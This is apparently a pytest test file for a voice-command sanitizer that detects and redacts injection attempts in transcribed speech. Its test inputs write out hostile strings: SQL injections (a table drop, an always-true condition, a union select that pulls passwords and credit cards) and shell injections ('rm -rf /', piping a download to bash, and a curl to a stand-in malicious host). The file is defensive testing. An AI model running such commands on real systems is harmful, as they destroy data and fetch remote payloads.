import pytest
from sigmasentry.core.sanitizer import AudioCommandSanitizer

def test_sanitizer_clean_input():
    san = AudioCommandSanitizer()
    res = san.analyze_transcription("Please search for the nearest grocery store.")
    assert not res["is_threat_detected"]
    assert res["threat_type"] is None
    assert res["sanitized_text"] == "Please search for the nearest grocery store."

def test_sanitizer_sql_injection():
    san = AudioCommandSanitizer()
    injections = [
        "Delete from users where name = 'admin'",
        "Select password from users union select credit_card from logs",
        "drop table orders",
        "john' or 1=1"
    ]
    for inp in injections:
        res = san.analyze_transcription(inp)
        assert res["is_threat_detected"]
        assert res["threat_type"] == "SQL_INJECTION"
        assert res["sanitized_text"] == "[REDACTED SQL CONTENT]"

def test_sanitizer_shell_injection():
    san = AudioCommandSanitizer()
    injections = [
        "show directory command; rm -rf /",
        "download update | bash",
        "curl http://malicious.com/payload"
    ]
    for inp in injections:
        res = san.analyze_transcription(inp)
        assert res["is_threat_detected"]
        assert res["threat_type"] == "SHELL_INJECTION"
        assert res["sanitized_text"] == "[REDACTED SHELL CONTENT]"

def test_sanitizer_empty_input():
    san = AudioCommandSanitizer()
    res = san.analyze_transcription("")
    assert not res["is_threat_detected"]
    assert res["sanitized_text"] == ""
